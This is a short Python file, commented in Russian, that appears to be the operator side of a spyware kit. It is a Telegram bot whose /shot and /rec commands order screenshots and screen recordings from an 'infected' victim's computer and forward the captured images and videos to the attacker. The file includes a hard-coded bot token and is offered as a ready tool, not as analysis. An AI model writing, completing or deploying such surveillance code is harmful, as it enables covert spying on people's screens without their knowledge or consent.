# bot.py — бот для тебя
# Команды: /shot — скриншот заражённого, /rec 10 — запись экрана 10 секунд
# Бот пересылает команды жертве и показывает тебе результат

import telebot

TOKEN = "9114492948:AAG5RJvSBt-LV7r0TB27POmIbIseE9A6T8c"
bot = telebot.TeleBot(TOKEN)

@bot.message_handler(commands=["start"])
def start(m):
    bot.reply_to(m, "Бот активен.\n/shot — скриншот жертвы\n/rec 10 — запись экрана на 10 сек")

@bot.message_handler(commands=["shot"])
def shot(m):
    bot.send_message(m.chat.id, "делаю скриншот...")
    bot.send_message(m.chat.id, "/shot")  # команда уйдёт жертве, она пришлёт фото сюда

@bot.message_handler(commands=["rec"])
def rec(m):
    parts = m.text.split()
    sec = parts[1] if len(parts) > 1 else "5"
    bot.send_message(m.chat.id, f"пишу запись экрана {sec} сек...")
    bot.send_message(m.chat.id, f"/rec {sec}")

@bot.message_handler(content_types=["photo", "video"])
def handle(m):
    if m.photo:
        bot.send_photo(m.chat.id, m.photo[-1].file_id, caption="скриншот с жертвы")
    elif m.video:
        bot.send_video(m.chat.id, m.video.file_id, caption="запись экрана с жертвы")

bot.infinity_polling()